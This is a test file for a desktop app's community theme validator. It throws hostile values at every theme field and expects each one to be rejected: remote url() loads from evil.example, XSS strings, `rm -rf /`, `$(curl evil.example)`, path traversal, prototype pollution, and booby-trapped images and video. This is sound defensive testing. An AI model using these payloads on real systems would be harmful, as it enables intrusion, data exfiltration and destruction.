'use strict';

// The gate for community themes (app/shared/theme-package.js), tried with what a hostile author
// would send: every value of a theme replaced by things that load, run or escape, broken and
// booby-trapped pictures, and files that are not themes at all.

const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const ROOT = path.join(__dirname, '..', '..');
const gate = require('../../app/shared/theme-package');
const ThemeTokens = require('../../src/renderer/ui/theme-tokens');

let failed = 0;
let passed = 0;
function check(name, fn) {
    try { fn(); passed++; console.log('  PASS  ' + name); }
    catch (error) { failed++; console.log('  FAIL  ' + name + '\n        ' + String(error.message).replace(/\n/g, '\n        ')); }
}

function builtinThemes() {
    const sandbox = { window: {}, console, ThemeTokens, localStorage: { getItem: () => null } };
    vm.createContext(sandbox);
    for (const file of ['theme-manager.js', 'theme-manager-builtins.js']) {
        vm.runInContext(fs.readFileSync(path.join(ROOT, 'src/renderer/ui', file), 'utf8'), sandbox);
    }
    return JSON.parse(JSON.stringify(sandbox.window.ThemeManager._getHardcodedThemes()));
}

const backgrounds = path.join(ROOT, 'src/assets/backgrounds');
const bundled = fs.readdirSync(backgrounds, { withFileTypes: true }).filter(f => f.isFile()).map(f => 'assets/backgrounds/' + f.name);
const { checkTheme, readPackage, writePackage, readIndex } = gate.createThemePackage({ definitions: ThemeTokens.definitions, tags: Object.keys(ThemeTokens.tags), bundled });

const builtins = builtinThemes();
const asTheme = ({ meta, colors, editor }) => ({ name: meta.name, author: 'Someone', description: 'A theme', type: meta.type, tags: meta.tags, colors, editor });
const base = () => JSON.parse(JSON.stringify(asTheme(builtins['kawaii-dark'])));
const clone = (value) => JSON.parse(JSON.stringify(value));
const pack = (theme, images = {}, extra = {}) => JSON.stringify({ format: gate.FORMAT, formatVersion: 1, theme, images, ...extra });

// 16 x 16 pictures made with sharp.
const WEBP = Buffer.from('UklGRjAAAABXRUJQVlA4ICQAAABwAQCdASoQABAABUB8JaACdAFAAAD+4cNztWx+Fbqqnr5TAAA=', 'base64');
const WEBP_LOSSLESS = Buffer.from('UklGRh4AAABXRUJQVlA4TBEAAAAvD8ADAAdQs840s/+BiOh/AAA=', 'base64');
const WEBP_WITH_EXIF = Buffer.from('UklGRhABAABXRUJQVlA4WAoAAAAIAAAADwAADwAAVlA4ICQAAABwAQCdASoQABAABUB8JaACdAFAAAD+4cNztWx+Fbqqnr5TAABFWElGxgAAAEV4aWYAAElJKgAIAAAABwASAQMAAQAAAAEAAAAaAQUAAQAAAGIAAAAbAQUAAQAAAGoAAAAoAQMAAQAAAAIAAAA7AQIAAgAAAHgAAAATAgMAAQAAAAEAAABphwQAAQAAAHIAAAAAAAAAOGMAAOgDAAA4YwAA6AMAAAYAAJAHAAQAAAAwMjEwAZEHAAQAAAABAgMAAKAHAAQAAAAwMTAwAaADAAEAAAD//wAAAqAEAAEAAAAQAAAAA6AEAAEAAAAQAAAAAAAAAA==', 'base64');
const changed = (bytes, edit) => { const copy = Buffer.from(bytes); edit(copy); return copy; };
const sized = (width, height) => changed(WEBP, b => { b.writeUInt16LE(width, 26); b.writeUInt16LE(height, 28); });

/** A theme with its own picture, and the pictures it needs. */
function pictured() {
    const theme = base();
    theme.colors.appBackground = 'app.webp';
    return { theme, images: { appBackground: WEBP.toString('base64'), thumb: WEBP.toString('base64') } };
}

// ---------------------------------------------------------------- honest themes
check('every builtin theme passes unchanged', () => {
    for (const [id, theme] of Object.entries(builtins)) {
        const result = checkTheme(asTheme(theme));
        assert.deepStrictEqual(result.problems, [], id);
        assert.deepStrictEqual(result.theme.colors, theme.colors, id);
        assert.deepStrictEqual(result.theme.editor, theme.editor, id);
        assert.deepStrictEqual(result.theme.tags, theme.meta.tags, id);
    }
});

check('a theme has one to three of the known tags, once each and in their order', () => {
    const tagged = (tags) => checkTheme({ ...base(), tags });
    assert.deepStrictEqual(tagged(['Neon', 'Anime', 'Neon']).theme.tags, ['Anime', 'Neon']);
    assert.deepStrictEqual(tagged(['Neon', 'Anime', 'Neon']).problems, []);
    for (const tags of [undefined, [], ['Anime', 'Cute', 'Neon', 'Retro'], 'Anime', { 0: 'Anime', length: 1 }, [['Anime']], ['anime'], ['constructor'], ['Cute|Neon']]) {
        assert.strictEqual(tagged(tags).problems.length, 1, JSON.stringify(tags));
        assert.match(tagged(tags).problems[0], /^tags/);
    }
});

check('a theme with a picture survives writing and reading', () => {
    const { theme } = pictured();
    const read = readPackage(writePackage(theme, { appBackground: WEBP, thumb: WEBP }));
    assert.deepStrictEqual(read.problems, []);
    assert.deepStrictEqual(read.theme.colors, theme.colors);
    assert.ok(read.images.appBackground.equals(WEBP) && read.images.thumb.equals(WEBP));
});

check('names in any script pass', () => {
    for (const name of ['Hoa Anh Đào', '夜桜 🌸', '봄날', 'Été d\'azur', 'Ночь', 'I ❤️ C++', 'ليل', 'Rosé (soft)']) {
        assert.deepStrictEqual(checkTheme({ ...base(), name }).problems, [], name);
    }
});

// ---------------------------------------------------------------- hostile values
const EVIL = [
    // load something from a stranger's computer
    'url(https://evil.example/x.png)', 'var(--nope, url(https://evil.example/x.png))', '\\75rl(https://evil.example/x)',
    'image-set("https://evil.example/x" 1x)', 'src("https://evil.example/x")', 'https://evil.example/x.png', '//evil.example/x.png',
    'file://evil/share/x.png', '\\\\evil\\share\\x.png', '@import "https://evil.example/x.css"', 'attr(data-x url)',
    // read this computer
    'app://app/@local?p=C:/Users', 'file:///C:/Windows/win.ini', 'C:\\Users\\me\\x.png', '../../../settings.json',
    'assets/backgrounds/../../../x.webm', 'assets/backgrounds/kawaii-dark.webm?x', 'ASSETS/backgrounds/kawaii-dark.webm', 'app.webp/../x',
    // run or break out
    '</style><script>alert(1)</script>', '<img src=x onerror=alert(1)>', '"><svg onload=alert(1)>', "'-alert(1)-'", 'javascript:alert(1)',
    'data:text/html,<script>alert(1)</script>', 'data:image/svg+xml;base64,PHN2Zz4=', '#fff;}body{display:none', '#fff}*{color:red', 'expression(alert(1))',
    '${process.env}', '{{constructor.constructor("alert(1)")()}}', '`rm -rf /`', '$(curl evil.example)',
    // look allowed and are not
    '#fff\n', ' #fff', '#fff ', '#ff', '#fffff', '#ggg', 'rgb(1 2 3)', 'rgba(1,2,3,1e9)', 'rgba(1,2,3)rgba(1,2,3)', 'rgba(1,2,3,.5', 'calc(1px)', 'env(x)', 'inherit',
    '\u202egnp.x', '#ff\u200bffff', '\0', 'x'.repeat(1e5),
    // not text or numbers at all
    ['#ffffff'], ['0, 0, 0'], [['#ffffff']], { toString: 'x' }, { color: '#ffffff' }, null, true, NaN, -1, 1e9, 0.1 + 1e6,
];
const TEXTS = ['name', 'author', 'description'];
const MARKUP = /[<>`$@#*|/\\{}[\]\p{C}]/u;
const leaves = (value, at = []) => value && typeof value === 'object'
    ? Object.entries(value).flatMap(([key, child]) => leaves(child, [...at, key])) : [at];
const put = (object, at, value) => { at.slice(0, -1).reduce((o, key) => o[key], object)[at.at(-1)] = value; };

check('no hostile value gets through any field', () => {
    const start = { ...base(), description: 'x' };
    // Every field a theme may have, not only those this one uses.
    for (const [key, { type }] of Object.entries(ThemeTokens.definitions)) {
        start.colors[key] ??= { color: '#112233', image: '', position: 'center center', raw: 'none' }[type] ?? 50;
    }
    start.colors.componentStyle = 'nord';
    start.editor.bracketPairs = ['#ffffff'];
    for (const entry of Object.values(start.editor.syntax)) entry.fontStyle = 'bold';
    assert.deepStrictEqual(checkTheme(start).problems, []);
    const fields = leaves(start);
    assert.ok(fields.length > 120, 'too few fields: ' + fields.length);
    let tried = 0;
    for (const at of fields) {
        const where = at.join('.');
        for (const value of EVIL) {
            if (at.at(-1) === 'inherit' && value === true) continue;
            const theme = clone(start);
            put(theme, at, value);
            const result = checkTheme(theme);
            const got = at.reduce((o, key) => o?.[key], result.theme);
            tried++;
            // The texts are only ever shown as text, so they may say "calc(1px)"; what makes a tag,
            // a link, a path or Markdown is still refused.
            if (TEXTS.includes(where) && !result.problems.length) {
                assert.ok(!MARKUP.test(got), `${where} kept ${JSON.stringify(got)}`);
                continue;
            }
            assert.ok(result.problems.length, `${where} let ${JSON.stringify(value).slice(0, 80)} through`);
            assert.ok(got === undefined || got === '' || got === 'dark' || JSON.stringify(got) !== JSON.stringify(value),
                `${where} kept ${JSON.stringify(value).slice(0, 80)}`);
        }
    }
    assert.ok(tried > 7000, 'too few tries: ' + tried);
});

check('the result never holds an address, whatever the input', () => {
    // Everything hostile at once; the rebuilt theme must be as clean as if it were empty.
    for (const value of EVIL) {
        const theme = clone(base());
        delete theme.editor.inherit;   // the one yes or no, which `true` would fit
        for (const at of leaves(theme)) if (at[0] !== 'type') put(theme, at, value);
        const { colors, editor, ...texts } = checkTheme(theme).theme;
        const tried = JSON.stringify(value).slice(0, 60);
        assert.deepStrictEqual([colors, editor], [{}, { syntax: {} }], tried);
        for (const text of Object.values(texts)) assert.ok(!MARKUP.test(text), `${tried} -> ${text}`);
    }
});

check('unknown names are refused, and skipped when reading a newer theme', () => {
    const extra = [
        t => { t.script = 'x'; }, t => { t.id = 'x'; }, t => { t.colors.appBackgroundUrl = '#fff'; }, t => { t.colors.css = '#fff'; },
        t => { t.editor.rules = []; }, t => { t.editor.syntax.evil = { color: '#fff' }; }, t => { t.editor.syntax.keyword.onload = 'x'; },
        t => { t.colors.constructor = '#fff'; }, t => { t.colors.toString = '#fff'; }, t => { t.editor.syntax.hasOwnProperty = { color: '#fff' }; },
        t => { t.tags = [...t.tags, 'Vaporwave']; },
    ];
    for (const add of extra) {
        const theme = base();
        add(theme);
        assert.strictEqual(checkTheme(theme).problems.length, 1, String(add));
        const lenient = checkTheme(theme, { allowUnknown: true });
        assert.deepStrictEqual(lenient.problems, [], String(add));
        assert.deepStrictEqual(lenient.theme, checkTheme(base()).theme, String(add));
    }
});

check('__proto__ in the file changes nothing', () => {
    const theme = JSON.stringify(base()).replace('"colors":{', '"colors":{"__proto__":{"polluted":"#fff"},').replace(/^\{/, '{"__proto__":{"polluted":1},');
    const result = checkTheme(JSON.parse(theme));
    assert.strictEqual(result.problems.length, 2);
    assert.strictEqual({}.polluted, undefined);
    assert.strictEqual(result.theme.colors.polluted, undefined);
    assert.strictEqual(Object.getPrototypeOf(result.theme.colors), Object.prototype);
});

check('texts: no links, hidden or stacked characters, or endless names', () => {
    const texts = ['', '   ', 'a  b', ' a', 'see evil.example', 'evil.example/x', 'www.evil.com', '\u202eabc', 'a\u200bb', 'a\u2066b', '\ufeffa', 'a\nb',
        '\u3164', '\u115f\u1160', '\uffa0', 'a\u00adb', 'a\u{e0041}', 'x'.repeat(41), 'Z' + '\u0300'.repeat(20), 'e\u0301', '<b>x</b>', '&lt;b', '[x](y)', '@everyone', '#1', '`x`', 'a|b', 'a/b', 'a\\b', '$x', '*x*'];
    for (const name of texts) {
        if (name === '&lt;b') continue;   // plain text: shown as it is, never as HTML
        assert.ok(checkTheme({ ...base(), name }).problems.length, JSON.stringify(name));
        if (name) assert.ok(checkTheme({ ...base(), author: name }).problems.length, 'author ' + JSON.stringify(name));
    }
    assert.ok(checkTheme({ ...base(), description: 'x'.repeat(121) }).problems.length);
});

check('text nobody can read is refused', () => {
    const cases = [
        [t => { t.colors.textPrimary = t.colors.bgPanel = t.colors.editorBg = '#101010'; }, 'colors.textPrimary'],
        [t => { t.colors.textPrimary = 'rgba(255, 255, 255, 0.02)'; }, 'colors.textPrimary'],
        [t => { t.editor.foreground = t.editor.background; }, 'editor.foreground'],
        [t => { t.colors.btnPrimaryText = t.colors.btnPrimaryBg = '#ff00ff'; }, 'colors.btnPrimaryText'],
    ];
    for (const [edit, where] of cases) {
        const theme = base();
        edit(theme);
        assert.ok(checkTheme(theme).problems.some(p => p.startsWith(where) && /too hard to read/.test(p)), where);
    }
});

check('a theme that leaves out what the text needs is refused', () => {
    for (const at of [['colors', 'textPrimary'], ['colors', 'bgPanel'], ['editor', 'foreground'], ['colors'], ['editor'], ['editor', 'syntax'], ['name'], ['author'], ['type']]) {
        const theme = base();
        delete at.slice(0, -1).reduce((o, key) => o[key], theme)[at.at(-1)];
        assert.ok(checkTheme(theme).problems.length, at.join('.'));
    }
});

// ---------------------------------------------------------------- files
check('files that are not themes are refused', () => {
    const deep = '['.repeat(2e5) + ']'.repeat(2e5);
    for (const source of ['', 'null', '1', '"x"', '[]', '{}', '{', '\0\0', '<html>', 'MZ\x90', deep, JSON.stringify(base()),
        pack(base()).replace('"formatVersion":1', '"formatVersion":2'), pack(base()).replace('sameko-theme', 'sameko-themes'), pack(null), pack([]), pack('x')]) {
        const result = readPackage(source);
        assert.ok(result.problems.length && !result.theme, source.slice(0, 40));
        assert.deepStrictEqual(result.images, {});
    }
    assert.match(readPackage('x'.repeat(gate.MAX_PACKAGE_BYTES + 1)).problems[0], /too large/);
    assert.ok(readPackage(pack(base(), {}, { install: 'evil.exe' })).problems.length);
    assert.ok(readPackage(pack(base(), [])).problems.length);
});

check('only a plain still picture of the right size passes', () => {
    const { theme, images } = pictured();
    assert.deepStrictEqual(readPackage(pack(theme, images)).problems, []);
    const riff = (chunks) => { const b = Buffer.concat([Buffer.from('RIFF\0\0\0\0WEBP', 'latin1'), chunks]); b.writeUInt32LE(b.length - 8, 4); return b; };
    const body = WEBP.subarray(12);
    const bad = {
        'an SVG': Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'.padEnd(80)),
        'a PNG': Buffer.concat([Buffer.from('89504e470d0a1a0a', 'hex'), Buffer.alloc(60)]),
        'a GIF': Buffer.from('GIF89a'.padEnd(60)),
        'a program': Buffer.from('MZ'.padEnd(80)),
        'a page': Buffer.from('<!doctype html><script>alert(1)</script>'.padEnd(80)),
        'nothing': Buffer.alloc(0),
        'zeros': Buffer.alloc(100),
        'lossless': WEBP_LOSSLESS,
        'with EXIF': WEBP_WITH_EXIF,
        'data after it': Buffer.concat([WEBP, Buffer.from('<script>alert(1)</script>')]),
        'data after it, counted in the size': riff(Buffer.concat([body, Buffer.from('EXIF\x04\0\0\0evil', 'latin1')])),
        'data before it': riff(Buffer.concat([Buffer.from('EXIF\x04\0\0\0evil', 'latin1'), body])),
        'an animation': riff(Buffer.concat([Buffer.from('VP8X\x0a\0\0\0\x02\0\0\0\x0f\0\0\x0f\0\0', 'latin1'), Buffer.from('ANIM\x06\0\0\0\0\0\0\0\0\0', 'latin1')])),
        'a wrong file size': changed(WEBP, b => b.writeUInt32LE(0xffffffff, 4)),
        'a wrong picture size': changed(WEBP, b => b.writeUInt32LE(0xfffffff0, 16)),
        'not a key frame': changed(WEBP, b => { b[20] |= 1; }),
        'no start code': changed(WEBP, b => { b[23] = 0; }),
        'cut short': WEBP.subarray(0, 40),
        'huge sides': sized(16383, 16383),
        'no width': sized(0, 100),
        'too small': sized(8, 8),
    };
    for (const [name, bytes] of Object.entries(bad)) {
        assert.throws(() => gate.checkImage(bytes, 'appBackground'), Error, name);
        const result = readPackage(pack(theme, { ...images, appBackground: bytes.toString('base64') }));
        assert.ok(result.problems.length && !result.theme && !result.images.appBackground, name);
    }
    assert.throws(() => gate.checkImage(sized(700, 400), 'thumb'), /wrong size/);
    assert.throws(() => gate.checkImage(changed(Buffer.concat([WEBP, Buffer.alloc(100 * 1024)]), () => { }), 'thumb'), /too large/);
    for (const kind of ['', 'x', 'constructor', '__proto__', '../app']) assert.throws(() => gate.checkImage(WEBP, kind), /unknown/, kind);
});

check('a picture is reduced to its image data before sharing', () => {
    assert.ok(gate.plainWebp(WEBP_WITH_EXIF).equals(WEBP));
    for (const other of [WEBP, WEBP_LOSSLESS, Buffer.from('<svg/>'), Buffer.alloc(0), WEBP_WITH_EXIF.subarray(0, 30)]) {
        assert.ok(gate.plainWebp(other).equals(other));
    }
    const cut = gate.plainWebp(WEBP_WITH_EXIF.subarray(0, 60));
    assert.throws(() => gate.checkImage(cut, 'thumb'));
    // A chunk that claims to be empty or endless must not keep the loop going.
    for (const size of [0, 0xffffffff]) assert.throws(() => gate.checkImage(gate.plainWebp(changed(WEBP_WITH_EXIF, b => b.writeUInt32LE(size, 16))), 'thumb'));
});

check('pictures must be plain base64 and match what the theme names', () => {
    const { theme, images } = pictured();
    const one = images.appBackground;
    const cases = {
        'data URL': { ...images, appBackground: 'data:image/webp;base64,' + one },
        'line breaks': { ...images, appBackground: one.slice(0, 20) + '\n' + one.slice(20) },
        'extra bits': { ...images, appBackground: one + 'AAAA' },
        'address': { ...images, appBackground: 'https://evil.example/x.webp' },
        'not text': { ...images, appBackground: [one] },
        'null': { ...images, appBackground: null },
        'unknown picture': { ...images, '../../app': one },
        'missing': { thumb: images.thumb },
        'no small one': { appBackground: one },
        'unused': { ...images, editorBackground: one },
    };
    for (const [name, value] of Object.entries(cases)) {
        const result = readPackage(pack(theme, value));
        assert.ok(result.problems.length && !result.theme, name);
    }
    assert.ok(readPackage(pack(base(), { thumb: one })).problems.length, 'a small picture without a large one');
    // A picture named where the other one belongs.
    const swapped = pictured();
    swapped.theme.colors.appBackground = 'editor.webp';
    assert.ok(readPackage(pack(swapped.theme, swapped.images)).problems.length, 'swapped');
});

check('writing refuses what reading would refuse, and says why', () => {
    const theme = base();
    theme.colors.accent = 'var(--x)';
    assert.throws(() => writePackage(theme, {}), (error) => error.problems.length === 1 && /^colors\.accent /.test(error.problems[0]));
});

// ---------------------------------------------------------------- the list of approved themes
const HASH = 'a'.repeat(64);
const entry = (id, edit = () => { }) => { const e = { id, rev: HASH, added: '2026-12-24', theme: base(), images: {} }; edit(e); return e; };
const index = (themes, extra = {}) => JSON.stringify({ format: gate.INDEX_FORMAT, formatVersion: 1, themes, ...extra });
const withPicture = (e, picture = { sha256: HASH, bytes: 100 }) => {
    e.theme.colors.appBackground = 'app.webp';
    e.images = { appBackground: picture, thumb: { sha256: HASH, bytes: 100 } };
};

check('the list keeps good themes and drops each bad one alone', () => {
    const bad = {
        'id with a path': entry('../../x'), 'id in capitals': entry('Good'), 'Windows device': entry('nul'), 'empty id': entry(''), 'long id': entry('x'.repeat(41)),
        'id not text': entry(['x']), 'rev in a list': entry('b1', e => { e.rev = [HASH]; }), 'no rev': entry('b2', e => { delete e.rev; }),
        'colour that loads': entry('b3', e => { e.theme.colors.accent = 'url(https://evil.example)'; }),
        'theme missing': entry('b4', e => { delete e.theme; }), 'images missing': entry('b5', e => { delete e.images; }),
        'hash is a path': entry('b6', e => withPicture(e, { sha256: '../'.repeat(20) + 'abcd', bytes: 100 })),
        'hash in a list': entry('b7', e => withPicture(e, { sha256: [HASH], bytes: 100 })),
        'picture too large': entry('b8', e => withPicture(e, { sha256: HASH, bytes: 1e9 })),
        'size not a number': entry('b9', e => withPicture(e, { sha256: HASH, bytes: '100' })),
        'picture missing': entry('b10', e => { e.theme.colors.appBackground = 'app.webp'; }),
        'twice': entry('good'), 'null': null, 'text': 'x', 'list': [],
    };
    const { themes, dropped } = readIndex(index([entry('good'), ...Object.values(bad), entry('pictured', withPicture)]));
    assert.deepStrictEqual(themes.map(t => t.id), ['good', 'pictured']);
    assert.strictEqual(dropped, Object.keys(bad).length);
    assert.deepStrictEqual(Object.keys(themes[1].images), ['appBackground', 'thumb']);
});

check('a list from a newer app still shows its themes, without what is new', () => {
    const { themes } = readIndex(index([entry('a', e => { e.theme.colors.somethingNew = 'url(x)'; e.theme.motion = {}; e.stars = 5; e.images.later = {}; })], { motd: '<b>x</b>' }));
    assert.strictEqual(themes.length, 1);
    assert.ok(!('somethingNew' in themes[0].theme.colors) && !('motion' in themes[0].theme) && !('stars' in themes[0]) && !('later' in themes[0].images));
    const at = 1798000000000;
    const down = [{ id: 'good', at, note: 'x' }, { id: '../x', at }, { id: 'no-time' }, { id: 'text', at: '<b>' }, null, 'good', [], { id: 'half', at: 0.5 }];
    assert.deepStrictEqual(readIndex(index([], { down })).down, [{ id: 'good', at }]);
    for (const none of [undefined, null, {}, 'good', 5]) assert.deepStrictEqual(readIndex(index([], { down: none })).down, []);
    assert.throws(() => readIndex(index([], { formatVersion: 2 })), error => error.code === 'newer');
});

check('a broken or huge list throws instead of showing something', () => {
    for (const source of ['', '{', '[]', 'null', '<!doctype html>', index({}), index([], { format: 'x' }), ' '.repeat(gate.MAX_INDEX_BYTES + 1)]) {
        assert.throws(() => readIndex(source), Error, source.slice(0, 40));
    }
});

/** A key frame as VP9 begins one, and any other frame. */
const keyFrame = (width, height) => {
    const [w, h] = [width - 1, height - 1];
    return Uint8Array.from([0x82, 0x49, 0x83, 0x42, w >> 12, (w >> 4) & 255, ((w & 15) << 4) | (h >> 12), (h >> 4) & 255, (h & 15) << 4, 0, 0, 1]);
};
const laterFrame = Uint8Array.from([0x86, 1, 2]);
const videoOf = (over = {}) => {
    const { width, height } = { width: 320, height: 180, ...over };
    return gate.writeVideo({ width, height, duration: 100, frames: [{ time: 0, data: keyFrame(width, height) }, { time: 33, data: laterFrame }, { time: 66, data: laterFrame }], ...over });
};

check('a video is only what the app makes, within the limits', () => {
    assert.deepStrictEqual(gate.checkVideo(videoOf()), { width: 320, height: 180, duration: 100 });
    assert.deepStrictEqual(gate.checkVideo(videoOf({ width: 1920, height: 16, duration: 20000 })), { width: 1920, height: 16, duration: 20000 });
    const key = { time: 0, data: keyFrame(320, 180) };
    const later = (time) => ({ time, data: laterFrame });
    const many = Array.from({ length: gate.VIDEO.maxFrames }, (_, i) => later(i + 1));
    // The last block: 9 bytes before its frame, the length in 4 of them, the flags last.
    const last = (change) => { const bytes = videoOf(); change(bytes, bytes.length - laterFrame.length - 9); return bytes; };
    const bad = {
        'too wide': videoOf({ width: 1921 }), 'too high': videoOf({ height: 1921 }), 'too narrow': videoOf({ width: 15 }), 'too low': videoOf({ height: 15 }),
        'too long': videoOf({ duration: 20001 }), 'half a millisecond': videoOf({ duration: 100.5 }), 'no length': videoOf({ duration: 0 }), 'NaN': videoOf({ duration: NaN }),
        'one frame': videoOf({ frames: [key] }), 'no frame': videoOf({ frames: [] }), 'too many frames': videoOf({ duration: 20000, frames: [key, ...many] }),
        'no key frame first': videoOf({ frames: [later(0), later(33)] }), 'starts late': videoOf({ frames: [{ ...key, time: 5 }, later(33)] }),
        'back in time': videoOf({ frames: [key, later(66), later(33)] }), 'the same time twice': videoOf({ frames: [key, later(33), later(33)] }),
        'a frame after the end': videoOf({ frames: [key, later(100)] }),
        'a frame of another size': videoOf({ frames: [key, { time: 33, data: keyFrame(640, 360) }] }),
        'not VP9': last((bytes, at) => { bytes[at + 9] = 1; }),
        'another VP9 profile': last((bytes, at) => { bytes[at + 9] = 0x96; }),
        'other flags on a frame': last((bytes, at) => { bytes[at + 8] = 0x08; }),
        'another track': last((bytes, at) => { bytes[at + 5] = 0x82; }),
        'a frame longer than the file': last((bytes, at) => { bytes[at + 4] += 1; }),
        'a frame shorter than what is there': last((bytes, at) => { bytes[at + 4] -= 1; }),
        'cut off': videoOf().subarray(0, -1), 'something behind it': Buffer.concat([videoOf(), Buffer.from([0])]),
        'too many bytes': videoOf({ frames: [key, { time: 33, data: Object.assign(new Uint8Array(gate.VIDEO.maxBytes), { 0: 0x86 }) }] }),
        'a picture': WEBP, 'empty': Buffer.alloc(0), 'text': 'x'.repeat(500), 'nothing': null,
    };
    for (const [what, bytes] of Object.entries(bad)) assert.throws(() => gate.checkVideo(bytes), Error, what);
});

check('a video stands only for the background of the window, and brings a picture for its card', () => {
    const colors = { ...base().colors, appBackground: 'app.webm' };
    const packed = JSON.parse(writePackage({ ...base(), colors }, { appBackground: Buffer.from(videoOf()), thumb: WEBP }));
    const { images, problems } = readPackage(JSON.stringify(packed));
    assert.deepStrictEqual(problems, []);
    assert.ok(images.appBackground.equals(Buffer.from(videoOf())));
    for (const change of [file => { file.images.appBackground = file.images.thumb; }, file => { file.images.thumb = file.images.appBackground; }, file => { delete file.images.thumb; },
        file => { file.theme.colors.appBackground = 'app.webp'; }, file => { file.theme.colors.editorBackground = 'app.webm'; file.images.editorBackground = file.images.appBackground; }]) {
        const file = structuredClone(packed);
        change(file);
        assert.ok(readPackage(JSON.stringify(file)).problems.length, String(change));
    }
});

check('folder names come from the name and are always safe', () => {
    assert.strictEqual(gate.slugOf('Hoa Anh Đào'), 'hoa-anh-dao');
    assert.strictEqual(gate.slugOf('  Rosé Pine — Dawn!! '), 'rose-pine-dawn');
    assert.strictEqual(gate.slugOf('../../etc/passwd'), 'etc-passwd');
    for (const name of ['夜桜', '...', '', 'CON', 'nul', null, undefined, { toString: 'x' }]) assert.strictEqual(gate.slugOf(name), '');
    for (const name of ['x'.repeat(200), 'a-'.repeat(60)]) assert.ok(gate.isId(gate.slugOf(name)), name);
});

console.log(`\n${passed} passed, ${failed} failed`);
process.exitCode = failed ? 1 : 0;
